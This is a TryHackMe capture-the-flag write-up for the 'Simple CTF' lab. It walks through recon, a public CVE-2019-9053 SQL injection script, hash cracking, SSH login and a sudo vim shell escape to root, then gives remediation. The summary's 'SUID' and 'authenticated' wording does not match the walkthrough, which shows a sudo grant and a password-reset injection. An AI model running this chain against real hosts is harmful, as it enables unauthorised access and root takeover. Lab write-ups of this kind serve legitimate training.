# Simple CTF — TryHackMe

**Category:** CMS Exploitation / Linux Privesc | **Difficulty:** Easy | **Type:** CTF Challenge

---

## 1. Executive Summary

A beginner-level box running CMS Made Simple, vulnerable to an authenticated SQL injection that leaks admin password hashes, which crack to valid SSH credentials. Local privilege escalation is achieved via a misconfigured `vim` SUID binary.

**Overall risk: High** — SQLi-derived credentials chained to root via SUID GTFOBins entry.

## 2. Scope & Methodology
- Full port scan and service enumeration
- CMS version fingerprinting and CVE lookup
- SQL injection exploitation (manual or `searchsploit` script)
- Offline hash cracking
- SUID `vim` privesc

## 3. Technical Walkthrough

### Recon
```bash
nmap -sV -p- <TARGET_IP>
```
Typical ports: 21 (FTP), 22 (SSH), 80 (HTTP, CMS Made Simple).

### Enumeration
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
Confirms CMS Made Simple via `/CHANGELOG.txt` or footer version string.

### Exploitation — SQLi
```bash
searchsploit cms made simple
```
The relevant exploit script (CVE-2019-9053) performs a blind SQL injection against the password-reset flow to dump the admin username/password hash:
```bash
python2 exploit.py -u http://<TARGET_IP> -f
```
Returns a salted hash of the form `<hash>:<salt>`.

### Cracking
```bash
hashcat -m 20 -a 0 'hash:salt' /usr/share/wordlists/rockyou.txt
```
(Mode 20 = md5($salt.$pass) — verify the exact CMSMS salting scheme before selecting mode.)

Cracked credentials are then tried against SSH (credential reuse is common in these labs):
```bash
ssh mitch@<TARGET_IP>
```

### Privilege Escalation
```bash
sudo -l
```
Output shows the user may run `vim` as root without a password:
```
(root) NOPASSWD: /usr/bin/vim
```
GTFOBins escalation:
```bash
sudo vim -c ':!/bin/bash'
```
Yields a root shell.

## 4. Findings

| # | Finding | Severity | CVSS 3.1 |
|---|---|---|---|
| F1 | CMS Made Simple SQL injection (CVE-2019-9053) | High | 8.6 |
| F2 | Password hash disclosure via SQLi | High | 7.5 |
| F3 | Credential reuse between CMS and SSH accounts | Medium | 6.5 |
| F4 | Passwordless `sudo` for `vim` (arbitrary shell escape) | Critical | 8.8 |

## 5. Remediation
1. Patch/upgrade CMS Made Simple; validate all input paths against injection.
2. Never reuse credentials across services/accounts.
3. Store password hashes with strong, salted KDFs to slow offline cracking.
4. Remove `sudo` grants for editors/interpreters with known shell-escape capability (`vim`, `less`, `man`, etc.) — see GTFOBins before granting any `sudo` NOPASSWD entry.

## 6. Skills Demonstrated
CVE-mapped SQLi exploitation via public PoC script, salted-hash cracking mode selection, GTFOBins-driven `sudo` misconfiguration abuse.
